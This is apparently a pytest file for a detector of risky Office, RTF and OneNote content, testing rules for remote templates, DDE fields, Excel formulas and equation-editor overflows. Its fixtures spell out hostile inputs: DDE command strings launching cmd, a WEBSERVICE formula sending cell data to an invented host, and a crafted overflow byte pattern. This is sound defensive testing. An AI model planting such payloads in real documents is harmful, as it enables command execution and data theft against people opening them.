"""Office: what loads by itself, whole field codes, formulas, equations. Every host is invented."""

from __future__ import annotations

import io
import struct
import sys
import zipfile
from pathlib import Path

import pytest

from docutracex.parsers import office, office_fields, office_rules, onenote, rtf

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"


def _pkg(tmp_path: Path, name: str, parts: dict[str, str]) -> dict[str, str]:
    p = tmp_path / name
    with zipfile.ZipFile(p, "w") as z:
        for n, t in {"[Content_Types].xml": "<Types/>", **parts}.items():
            z.writestr(n, t)
    fs = office_rules.analyze_ooxml(p)["findings"] + ((office.analyze(p, p.suffix) or {}).get("findings") or [])
    return {f["rule"]: f["severity"] for f in fs}


def _rel(typ: str, target: str, mode: str = "External") -> str:
    return (f'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r1" Type="{REL}/{typ}" '
            f'Target="{target}" TargetMode="{mode}"/></Relationships>')


@pytest.mark.parametrize(("typ", "target", "want"), [
    ("attachedTemplate", "https://plantillas.example/a.dotm", {"remote_template": "high"}),
    ("attachedTemplate", "file:///C:\\Plantillas\\a.dotx", {}),
    ("attachedTemplate", "file:///\\\\198.51.100.7\\a\\b.dotm", {"remote_template": "high", "unc_file_target": "high"}),
    ("oleObject", "file:///C:\\Datos\\ventas.xlsx", {"linked_file": "low"}),
    ("oleObject", "https://facturas.example/a.html", {"external_ole_object": "high"}),
    ("externalLinkPath", "file:///\\\\srv01\\ventas\\a.xlsx", {}),
    ("externalLinkPath", "https://empresa.sharepoint.com/a.xlsx", {}),
    ("externalLinkPath", "https://facturas.example/a.xlsx", {"remote_workbook": "medium"}),
    ("hyperlink", "https://www.visor.example/ayuda", {}),
    ("hyperlink", "https://facturas.example/a.exe", {"office_program_link": "high"}),
    ("hyperlink", "search-ms:query=a", {"office_protocol_link": "high"}),
    ("image", "https://www.visor.example/logo.png", {"remote_image": "low"}),
    ("image", "https://facturas.example/t/9f2", {"remote_image": "medium"}),
])
def test_relationships(tmp_path: Path, typ: str, target: str, want: dict[str, str]) -> None:
    assert _pkg(tmp_path, "a.docx", {"word/_rels/document.xml.rels": _rel(typ, target)}) == want


def _field(*runs: str) -> str:
    def fc(k: str) -> str:
        return f'<w:r><w:fldChar w:fldCharType="{k}"/></w:r>'
    return (f'<w:document xmlns:w="{W}"><w:body><w:p>{fc("begin")}' + "".join(f"<w:r><w:instrText>{r}</w:instrText></w:r>" for r in runs)
            + f'{fc("end")}</w:p></w:body></w:document>')


def test_a_field_cut_in_runs_is_read_whole(tmp_path: Path) -> None:
    assert _pkg(tmp_path, "a.docx", {"word/document.xml": _field("DD", "EAU", "TO c:\\\\a.exe")}) == {"dde_auto": "high"}
    assert _pkg(tmp_path, "b.docx", {"word/document.xml": _field('MERGEFIELD ', '"ADDENDUM_DDE"')}) == {}
    assert _pkg(tmp_path, "c.docx", {"word/footnotes.xml": _field("DDE cmd")}) == {"dde": "high"}


def test_letters_given_as_numbers() -> None:
    assert office_fields.plain("QUOTE 68 68 69") == "DDE" and office_fields.plain("QUOTE texto") == "QUOTE texto"


SHEET = '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row><c><f>{}</f></c></row></sheetData></worksheet>'


@pytest.mark.parametrize(("formula", "want"), [
    ("cmd|'/c calc'!A0", {"excel_dde_formula": "high"}), ('WEBSERVICE("https://facturas.example/?a="&amp;A1)', {"webservice": "high"}),
    ('WEBSERVICE("https://cambio.example/eur")', {"webservice": "medium"}), ('HYPERLINK("https://visor.example","ver")', {"hyperlink_fn": "info"}),
    ("SUM(A1:A9)", {}), ('IF(A1="a|b",1,0)', {})])
def test_formulas(tmp_path: Path, formula: str, want: dict[str, str]) -> None:
    assert _pkg(tmp_path, "a.xlsx", {"xl/workbook.xml": '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>',
                                     "xl/worksheets/sheet1.xml": SHEET.format(formula)}) == want


def test_other_parts_of_a_workbook(tmp_path: Path) -> None:
    got = _pkg(tmp_path, "a.xlsx", {
        "xl/externalLinks/externalLink1.xml": '<externalLink><ddeLink ddeService="cmd" ddeTopic="/c calc"/></externalLink>',
        "xl/connections.xml": '<connections><connection><webPr url="https://facturas.example/t"/></connection></connections>',
        "customUI/customUI.xml": '<customUI onLoad="https://facturas.example/a.dotm!Abrir"/>'})
    assert {"excel_dde_link": "high", "excel_web_connection": "medium", "ribbon_remote_macro": "high"}.items() <= got.items()


def test_a_slide_that_acts_when_the_mouse_passes(tmp_path: Path) -> None:
    got = _pkg(tmp_path, "a.pptx", {"ppt/slides/slide1.xml": '<p:sld xmlns:p="p" xmlns:a="a"><a:hlinkMouseOver action="ppaction://macro?name=x"/>'
                                    '<a:hlinkClick action="ppaction://program"/></p:sld>'})
    assert got["ppt_macro_action"] == got["ppt_program_action"] == "high"


def test_a_damaged_part_does_not_hide_the_others(tmp_path: Path) -> None:
    got = _pkg(tmp_path, "a.docx", {"word/settings.xml": "<w:broken", "word/_rels/settings.xml.rels": _rel("attachedTemplate", "https://plantillas.example/a")})
    assert got == {"remote_template": "high"}


def test_equations_and_exploits() -> None:
    header = struct.pack("<HIHII", 28, 0x20000, 0xC16D, 60, 0).ljust(28, b"\0")
    real = header + b"\x03\x01\x01\x03\x0a\x0a\x01\x12\x83a\x00\x12\x83+\x00\x00\x00"
    assert office_rules.equation_exploit(real) == ""
    font = header + b"\x03\x01\x01\x03\x0a\x0a\x01\x08\x5a\x5a" + b"\xb8\x44\xeb\x71" * 12 + b"\0"
    assert "font" in office_rules.equation_exploit(font)
    assert office_rules.equation_exploit(None) and office_rules.equation_exploit(b"\x9c\xfe\x11" * 40)
    assert "http" in office_rules.equation_exploit(real + b"http://facturas.example/a")


def test_a_local_template_of_an_rtf(tmp_path: Path) -> None:
    for target, want in ((r"file:///C:\\Plantillas\\a.dot", False), ("https://plantillas.example/a.dot", True)):
        p = tmp_path / "a.rtf"
        p.write_text("{\\rtf1{\\*\\template " + target + "}Factura}")
        assert ("remote_template" in {f["rule"] for f in rtf.analyze(p, ".rtf")["findings"]}) is want


def test_pictures_of_a_notebook_are_not_bait() -> None:
    assert ".png" in onenote._PICTURES and not onenote._RISKY & (onenote._PICTURES | onenote._DOCUMENTS)


def test_the_sample(tmp_path: Path) -> None:
    import samplegen
    p = tmp_path / "f.docx"
    p.write_bytes(samplegen.load().split_fields_docx())
    assert zipfile.is_zipfile(io.BytesIO(p.read_bytes()))
    got = {f["rule"]: f["severity"] for f in office_rules.analyze_ooxml(p)["findings"] + office.analyze(p, ".docx")["findings"]}
    assert {"dde_auto": "high", "vsto_addin": "high", "office_unc_link": "high", "alt_chunk": "medium", "enable_content_lure": "medium"}.items() <= got.items()
